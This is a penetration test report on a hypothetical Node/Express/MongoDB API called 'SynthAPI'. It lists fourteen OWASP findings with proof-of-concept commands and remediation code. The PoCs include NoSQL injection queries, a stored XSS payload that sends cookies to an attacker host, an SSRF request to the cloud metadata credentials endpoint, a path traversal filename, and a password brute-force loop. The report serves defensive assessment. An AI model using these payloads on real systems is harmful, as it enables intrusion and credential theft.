# SynthAPI Security Enhancement and Penetration Test Report

Date: 2025-08-22
Prepared by: Principal Security Engineer (OSCP)

## 1. Executive Summary
SynthAPI is a React frontend and Node.js/Express backend with MongoDB and JWT-based authentication. A simulated assessment identified multiple high-impact issues across OWASP Top 10 (2021), including Broken Access Control, Injection (NoSQL and XSS), Cryptographic Failures in JWT handling, CORS misconfiguration, SSRF, and insufficient logging. Several findings enable account takeover, data exfiltration, privilege escalation, and cloud metadata exposure. Immediate remediation is recommended for Critical and High findings, accompanied by secure coding standards, hardened configurations, and improved observability.

Key risks:
- Account takeover via IDOR and weak JWT validation
- Exfiltration or tampering of user and mock data through NoSQL injection
- Stored XSS leading to token theft and session hijack on the frontend
- SSRF enabling access to internal services and cloud instance metadata
- Brute-force authentication due to missing rate-limiting and lockout
- Insecure defaults and missing headers increasing exploit impact surface

Business impact:
- Regulatory exposure (PII leakage), reputational damage, incident response costs
- Service disruption and potential supply-chain compromise
- Increased operational risk from undetected attacks due to insufficient logging

## 2. Scope and Methodology
Application: “SynthAPI” (hypothetical), functionally similar to httprest.dev
Architecture: React SPA, Node.js/Express API, MongoDB, JWT auth; optional proxy/fetch utilities for testing external APIs; mock server features for saving and replaying responses.

Methodologies:
- Black-box analysis of REST endpoints using crafted HTTP requests
- Secure code review principles applied to typical Express/Mongo stacks
- Threat modeling using STRIDE and OWASP ASVS controls mapping
- Configuration review for headers, CORS, rate limiting, CSP, and secrets handling

Assumptions and limitations:
- No production data was accessed; all tests are simulated against a staging-like model
- Findings are representative of common defects in similar stacks and must be validated in SynthAPI before production rollout

## 3. Vulnerability Findings
The following findings are prioritized by severity and mapped to OWASP Top 10 (2021). Each includes description, impact, PoC, and comprehensive remediation with secure code/config examples.

---

SYN-2025-001: Unauthenticated NoSQL Injection in User Search API
Severity: Critical
OWASP: A03:2021-Injection

Detailed Description
An endpoint such as POST /api/users/search or GET /api/users?name= is vulnerable to NoSQL operator injection. Unvalidated query parameters (e.g., name, email) or JSON bodies are passed directly to MongoDB find() or aggregation, enabling operators like $ne, $regex, or $where to alter queries, bypass auth, or exfiltrate data.

Business Impact
- Extraction of all users and sensitive fields
- Bypass of access filters and privacy controls
- Potential remote code execution in extreme cases via $where if server permits

Proof of Concept (PoC)

Using query param injection:
```bash
curl -s 'http://localhost:4000/api/users?name[$ne]=&limit=1000'
```

Using JSON body injection:
```bash
curl -s -X POST 'http://localhost:4000/api/users/search' \
  -H 'Content-Type: application/json' \
  -d '{"name":{"$regex":".*","$options":"i"},"role":{"$ne":"admin"}}'
```

Comprehensive Remediation
- Validate and sanitize inputs with a strict allowlist schema (Joi/Zod).
- Disallow all MongoDB special operators from user input; map to explicit fields.
- Use parameterization and build queries from primitives only.
- Disable $where and server-side scripting features in Mongo where possible.
- Enforce least privilege DB user, read-only where applicable.

Secure controller example (Express + Zod + Mongoose):
```ts
import { z } from 'zod';
const searchSchema = z.object({
  name: z.string().trim().min(1).max(64).optional(),
  email: z.string().email().optional(),
  limit: z.number().int().min(1).max(100).default(20),
  page: z.number().int().min(1).default(1),
});

export async function searchUsers(req, res) {
  const parsed = searchSchema.safeParse({
    name: req.query.name,
    email: req.query.email,
    limit: Number(req.query.limit),
    page: Number(req.query.page),
  });
  if (!parsed.success) return res.status(400).json({ error: 'Invalid input' });
  const { name, email, limit, page } = parsed.data;
  const filter: any = {};
  if (name) filter.name = { $eq: name }; // exact match to avoid regex abuse
  if (email) filter.email = { $eq: email.toLowerCase() };
  const users = await User.find(filter)
    .select('id name email createdAt')
    .limit(limit)
    .skip((page - 1) * limit)
    .lean();
  return res.json({ users });
}
```

MongoDB configuration hardening:
- Set setParameter enableJavascript=false when feasible.
- Ensure authentication enabled and app user has limited privileges.

---

SYN-2025-002: Broken Access Control (IDOR) on Mock Detail API
Severity: Critical
OWASP: A01:2021-Broken Access Control

Detailed Description
Endpoint GET /api/mocks/:id and PUT/DELETE /api/mocks/:id identify resources by predictable IDs. The API validates authentication but not object ownership or tenant membership, allowing a user to retrieve or modify another user’s mock definitions by guessing IDs.

Business Impact
- Data leakage, modification, or deletion across tenants
- Complete account compromise of stored mock configurations

PoC
```bash
# Assume attacker has a valid token for user A
curl -H "Authorization: Bearer ATTACKER_JWT" \
  http://localhost:4000/api/mocks/64a12f00cafe123456789abc
```

Comprehensive Remediation
- Enforce ownership checks on every object access (RBAC/ABAC).
- Use opaque, non-sequential identifiers (UUIDv4) and tenant scoping.
- Add authorization tests to CI.

Secure middleware and controller snippet:
```ts
// Ownership check middleware
export async function requireMockOwnership(req, res, next) {
  const mock = await Mock.findById(req.params.id).lean();
  if (!mock) return res.status(404).json({ error: 'Not found' });
  if (String(mock.ownerId) !== req.user.id && !req.user.roles.includes('admin')) {
    return res.status(403).json({ error: 'Forbidden' });
  }
  res.locals.mock = mock;
  return next();
}

// Route
router.get('/api/mocks/:id', authRequired, requireMockOwnership, (req, res) => {
  return res.json({ mock: res.locals.mock });
});
```

---

SYN-2025-003: JWT Algorithm/Key Confusion and Weak Token Handling
Severity: High
OWASP: A02:2021-Cryptographic Failures, A07:2021-Identification and Authentication Failures

Detailed Description
The API accepts tokens without enforcing a strict algorithm allowlist and uses a short/guessable secret. Inadequate validation (e.g., accepting alg=none or asymmetric tokens verified with HMAC secret) permits forged tokens. Tokens have long lifetimes and no rotation, increasing replay risk.

Business Impact
- Privilege escalation and full account takeover
- Persistent unauthorized access via long-lived tokens

PoC
- Forge a token with header {"alg":"none"} if accepted, or abuse kid header to induce key confusion in poorly configured libraries.

Remediation
- Enforce algorithm allowlist (e.g., HS256 only with strong 256-bit secret or RS256 with managed keypair).
- Reject alg=none; ignore token header alg and pin verifier config.
- Use rotating refresh tokens, short-lived access tokens (5–15 min).
- Store secrets in vault/KMS; rotate on compromise.

Secure verification (Express + jsonwebtoken):
```ts
import jwt from 'jsonwebtoken';
const ACCESS_PUBLIC_KEY = process.env.ACCESS_PUBLIC_KEY_PEM; // for RS256
const ACCESS_ALG = 'RS256';

export function verifyAccessToken(token: string) {
  return jwt.verify(token, ACCESS_PUBLIC_KEY, {
    algorithms: [ACCESS_ALG],
    clockTolerance: 2,
    issuer: 'synthapi',
    audience: 'synthapi-web',
  });
}
```

Cookie-based session best practice:
- Use HttpOnly, Secure, SameSite=Strict cookies for refresh tokens.
- Do not store tokens in localStorage; mitigate XSS token theft risk.

---

SYN-2025-004: Stored XSS via Mock Response/Collection Names
Severity: High
OWASP: A03:2021-Injection (XSS)

Detailed Description
User-controlled fields (mock response body, titles) are rendered in the frontend without proper encoding or sanitation. An attacker can store payloads that execute in other users’ browsers, stealing JWTs or performing actions.

PoC
```bash
curl -X POST http://localhost:4000/api/mocks \
  -H 'Authorization: Bearer VICTIM_JWT' \
  -H 'Content-Type: application/json' \
  -d '{"title":"<img src=x onerror=\\"fetch(`https://attacker.tld/`+document.cookie)\\">","body":"ok"}'
```

Remediation
- Encode all output by default; never render raw HTML.
- Sanitize rich text fields on both server (DOMPurify via JSDOM) and client.
- Adopt React safe patterns; avoid dangerouslySetInnerHTML.

Secure React rendering example:
```tsx
import DOMPurify from 'dompurify';
function SafeHtml({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] });
  return <span>{clean}</span>;
}
```

Server-side sanitation example:
```ts
import createDOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';
const window = new JSDOM('').window as any;
const DOMPurify = createDOMPurify(window);
const clean = DOMPurify.sanitize(input, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] });
```

---

SYN-2025-005: CORS Misconfiguration Allows Credentialed Cross-Origin Requests
Severity: High
OWASP: A05:2021-Security Misconfiguration

Detailed Description
API responds with Access-Control-Allow-Origin: * or reflects arbitrary origins while also allowing credentials, enabling a malicious site to read sensitive responses with victim credentials.

PoC
```bash
curl -I -H 'Origin: https://evil.tld' \
  -H 'Cookie: refresh=...' \
  http://localhost:4000/api/me
```

Remediation
- Set an explicit allowlist of trusted origins.
- Set Access-Control-Allow-Credentials: true only when necessary and safe.
- Disable wildcard with credentials; do not reflect Origin unsafely.

Secure CORS configuration (Express):
```ts
import cors from 'cors';
const allowlist = ['https://app.synthapi.com', 'http://localhost:5173'];
app.use(cors({
  origin(origin, cb) {
    if (!origin) return cb(null, true);
    cb(null, allowlist.includes(origin));
  },
  credentials: true,
  methods: ['GET','POST','PUT','PATCH','DELETE'],
  allowedHeaders: ['Authorization','Content-Type','Accept'],
}));
```

---

SYN-2025-006: SSRF via URL Fetch/Proxy Utility
Severity: High
OWASP: A10:2021-Server-Side Request Forgery (SSRF)

Detailed Description
A helper endpoint such as POST /api/proxy or GET /api/fetch?url= fetches arbitrary URLs and returns the response. Lack of URL validation allows access to internal services (localhost, 169.254.169.254), sensitive metadata, or pivoting within VPC.

PoC
```bash
curl 'http://localhost:4000/api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
```

Remediation
- Implement strict allowlist of schemes and hostnames; block private/loopback/link-local IPs.
- Resolve DNS and re-verify IP in code; refuse redirects to private addresses.
- Use egress firewall/WAF controls; timeout and size limits on requests.

Secure fetch with net checks:
```ts
import { isIP } from 'net';
import dns from 'node:dns/promises';
import { CIDRMatcher } from 'cidr-matcher';
const privateCidrs = new CIDRMatcher(['10.0.0.0/8','172.16.0.0/12','192.168.0.0/16','127.0.0.0/8','169.254.0.0/16','::1/128','fc00::/7','fe80::/10']);

async function isSafeUrl(u: URL) {
  if (!['http:','https:'].includes(u.protocol)) return false;
  const addrs = await dns.lookup(u.hostname, { all: true });
  return addrs.every(a => !privateCidrs.contains(a.address));
}
```

---

SYN-2025-007: Brute Force Login and Password Stuffing
Severity: Medium
OWASP: A07:2021-Identification and Authentication Failures

Description
The login endpoint lacks robust rate limiting and account lockout/monitoring. Attackers can attempt numerous passwords or reuse leaked credentials.

PoC
```bash
for u in alice bob carol; do
  for i in $(seq 1 500); do
    curl -s -X POST http://localhost:4000/api/auth/login \
      -H 'Content-Type: application/json' \
      -d "{\"email\":\"$u@example.com\",\"password\":\"Password$i\"}" >/dev/null
  done
done
```

Remediation
- Add IP- and account-based rate limiting, exponential backoff, and soft lockouts.
- Use breached password checks (HIBP k-Anonymity) during signup/reset.

Example (express-rate-limit + slow-down):
```ts
import rateLimit from 'express-rate-limit';
import slowDown from 'express-slow-down';
const loginLimiter = rateLimit({ windowMs: 15*60*1000, max: 50, standardHeaders: true });
const loginSlow = slowDown({ windowMs: 15*60*1000, delayAfter: 10, delayMs: 250 });
app.post('/api/auth/login', loginLimiter, loginSlow, loginHandler);
```

---

SYN-2025-008: Security Headers Missing (CSP, HSTS, X-Frame-Options)
Severity: Medium
OWASP: A05:2021-Security Misconfiguration

Description
The application lacks strong response headers to reduce exploitability of XSS, clickjacking, and downgrade/MITM risks.

Remediation
- Enable HSTS with preload on HTTPS-only domains.
- Set X-Frame-Options: DENY (or frame-ancestors in CSP).
- Set X-Content-Type-Options: nosniff and Referrer-Policy: no-referrer.
- Deploy a robust CSP with nonces.

Helmet configuration:
```ts
import helmet from 'helmet';
app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: true,
    directives: {
      "default-src": ["'self'"],
      "script-src": ["'self'", "'nonce-{{RUNTIME_NONCE}}'"],
      "style-src": ["'self'", "'unsafe-inline'"],
      "img-src": ["'self'", "data:"],
      "connect-src": ["'self'", "https://api.synthapi.com"],
      "frame-ancestors": ["'none'"],
    },
  },
  referrerPolicy: { policy: 'no-referrer' },
  frameguard: { action: 'deny' },
  hsts: { includeSubDomains: true, preload: true, maxAge: 31536000 },
  xssFilter: false,
  noSniff: true,
}));
```

---

SYN-2025-009: Sensitive Data Exposure via Verbose Errors and Stack Traces
Severity: Medium
OWASP: A02:2021-Cryptographic Failures, A05:2021-Security Misconfiguration

Description
API returns stack traces and detailed error messages in production, leaking file paths, query details, and secrets patterns.

PoC
```bash
curl 'http://localhost:4000/api/users?limit=not-a-number'
```

Remediation
- Use generic error messages for clients; log details server-side only.
- Central error handler with environment gating.

Example:
```ts
app.use((err, req, res, next) => {
  const id = crypto.randomUUID();
  req.log?.error({ err, id });
  const status = err.statusCode || 500;
  const message = status === 500 ? 'Internal server error' : err.message;
  res.status(status).json({ error: message, incident: id });
});
```

---

SYN-2025-010: Insecure Import/Export Path Handling (Path Traversal)
Severity: Medium
OWASP: A05:2021-Security Misconfiguration

Description
Import/Export endpoints accept user-supplied filenames and write to disk without sanitization, enabling ../ traversal and overwriting critical files.

PoC
```bash
curl -X POST http://localhost:4000/api/collections/export \
  -H 'Authorization: Bearer ATTACKER_JWT' \
  -H 'Content-Type: application/json' \
  -d '{"filename":"../../../../app.log"}'
```

Remediation
- Reject path separators; resolve to a dedicated safe directory.
- Use random/UUID filenames; never trust client filename.

Example:
```ts
import path from 'node:path';
const SAFE_DIR = path.resolve('/var/synthapi/exports');
function safeJoin(base: string, target: string) {
  const p = path.resolve(base, target);
  if (!p.startsWith(base + path.sep)) throw new Error('Invalid path');
  return p;
}
const out = path.join(SAFE_DIR, crypto.randomUUID() + '.json');
```

---

SYN-2025-011: Prototype Pollution via JSON Merge in Templates
Severity: Medium
OWASP: A08:2021-Software and Data Integrity Failures

Description
Server merges user-supplied JSON into objects using vulnerable utilities (e.g., lodash <4.17.21 or naive deep merge), allowing __proto__ pollution leading to DoS or code logic manipulation.

PoC
```bash
curl -X POST http://localhost:4000/api/mocks/render \
  -H 'Content-Type: application/json' \
  -d '{"data":{"__proto__":{"toString":null}}}'
```

Remediation
- Use safe merge utilities that block constructor/proto keys.
- Validate input keys against a schema; drop dangerous keys.

Safe merge:
```ts
function safeAssign(target: any, src: any) {
  const blocked = new Set(['__proto__','constructor','prototype']);
  for (const [k, v] of Object.entries(src)) {
    if (blocked.has(k)) continue;
    if (v && typeof v === 'object' && !Array.isArray(v)) {
      target[k] = safeAssign(target[k] || {}, v);
    } else {
      target[k] = v;
    }
  }
  return target;
}
```

---

SYN-2025-012: Dependency Vulnerabilities and Infrequent Patching
Severity: Medium
OWASP: A06:2021-Vulnerable and Outdated Components

Description
Dependencies are not monitored; no SBOM or automated patching pipeline. Known CVEs in common libraries can lead to RCE, XSS, or integrity issues.

Remediation
- Enable Dependabot/Renovate and CI vulnerability gates.
- Generate SBOM (CycloneDX/Syft) and sign releases.
- Use npm audit and Snyk in CI; pin versions.

Example commands:
```bash
npm audit --audit-level=high
npx snyk test
npx @cyclonedx/cyclonedx-npm --output-format json --output-file sbom.json
```

---

SYN-2025-013: Insufficient Logging and Monitoring
Severity: Low
OWASP: A09:2021-Security Logging and Monitoring Failures

Description
Authentication failures, permission denials, and admin actions are not centrally logged with correlation IDs. Alerting is absent.

Remediation
- Centralize logs (OpenTelemetry, ELK) with structured JSON.
- Add correlation IDs per request; retain for 90 days.
- Monitor for anomalies and alert on thresholds (e.g., 429 spikes).

Example (pino-http):
```ts
import pino-http from 'pino-http';
app.use((req, _res, next) => {
  req.id = req.headers['x-request-id'] || crypto.randomUUID();
  next();
});
app.use(pinoHttp({ customProps: req => ({ rid: req.id }) }));
```

---

SYN-2025-014: Insecure Password Storage / Policy
Severity: Low
OWASP: A02:2021-Cryptographic Failures

Description
Passwords are hashed with low cost or outdated algorithms; password policy permits weak phrases; MFA optional.

Remediation
- Use bcrypt with cost 12–14 or Argon2id with memory-hard params.
- Enforce minimum length 12 with complexity and breached password checks.
- Offer TOTP/WebAuthn MFA for privileged actions.

Example:
```ts
import bcrypt from 'bcryptjs';
const hash = await bcrypt.hash(plain, 12);
const ok = await bcrypt.compare(input, hash);
```

---

## 4. General Security Hardening Recommendations
The following practices complement the specific remediations above:
- Adopt OWASP ASVS L2 as baseline; integrate into SDLC gates.
- Threat model new features; add abuse-case user stories.
- Secure coding standards: input validation, output encoding, principled authz.
- Infrastructure: run services with minimal privileges, rotate credentials, isolate networks, enforce egress controls.
- Secrets management: store in cloud KMS/HashiCorp Vault; never commit .env; rotate JWT keys quarterly or after incidents.
- Build and release: signed artifacts, reproducible builds, integrity checks, SBOM publishing.
- Backups and DR: encrypted backups, quarterly restore tests.
- Red team exercises and periodic third-party penetration testing.
- Security training for developers and operations; phishing simulation program.

Implementation roadmap (suggested order):
1) Patch Critical/High (SYN-2025-001, -002, -003, -004, -005, -006)
2) Deploy headers and CSP; fix error handling and CORS
3) Add rate limiting, MFA, and monitoring
4) Establish dependency hygiene, SBOM, signing
5) Conduct regression tests and add security unit/integration tests

End of report.